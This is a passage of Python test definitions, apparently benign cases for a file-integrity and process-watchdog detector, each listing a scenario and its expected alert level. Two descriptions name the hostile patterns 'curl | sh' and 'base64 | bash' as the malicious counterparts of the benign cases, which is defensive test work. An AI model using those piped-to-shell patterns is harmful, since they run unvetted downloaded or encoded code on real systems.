    Case(
        "ben_format_csv",
        "benign",
        "data_rewrite",
        "mutating",
        "Scheduled job rewrites a CSV with reordered columns.",
        "no alert (export path declared volatile)",
        _ben_format_csv,
    ),
    Case(
        "ben_pip_install_vendor",
        "benign",
        "package_install",
        "mutating",
        "Vendored package installed: four .py modules plus dist-info.",
        "no alert (vendor path declared volatile; MEDIUM at most)",
        _ben_pip_install_vendor,
    ),
    Case(
        "ben_build_executable",
        "benign",
        "build",
        "mutating",
        "Build step drops an executable helper script.",
        "no alert (declared build window; MEDIUM at most)",
        _ben_build_executable,
        maintenance_paths=("bin/*",),
    ),
    Case(
        "ben_prune_in_declared_window",
        "benign",
        "deploy_prune",
        "mutating",
        "A deploy removes a documentation file inside its declared window, as real deploys "
        "do. With acceptance it is LOW while the window is open and silent after it closes; "
        "without it, every cycle afterwards raised file_deleted at HIGH.",
        "LOW during the window, no HIGH, recorded and accepted when it closes",
        _ben_prune_in_window,
        maintenance_paths=("docs/*",),
        policy_dependent=True,
    ),
    Case(
        "ben_new_static_asset",
        "benign",
        "asset_add",
        "soft",
        "New non-executable static asset (SVG).",
        "no alert (MEDIUM at most)",
        _ben_new_static_asset,
    ),
    # --- benign process command lines ------------------------------------------------
    Case(
        "ben_proc_backup",
        "benign",
        "process_backup",
        "clean",
        "Operator tar backup of the application tree.",
        "no alert",
        _ben_proc_backup,
        "process_watchdog",
    ),
    Case(
        "ben_proc_download",
        "benign",
        "process_download",
        "clean",
        "curl fetching an archive to a file: the benign twin of curl | sh.",
        "no alert",
        _ben_proc_download,
        "process_watchdog",
    ),
    Case(
        "ben_proc_decode",
        "benign",
        "process_decode",
        "clean",
        "base64 decoding to a file: the benign twin of base64 | bash.",
        "no alert",
        _ben_proc_decode,
        "process_watchdog",
    ),
)
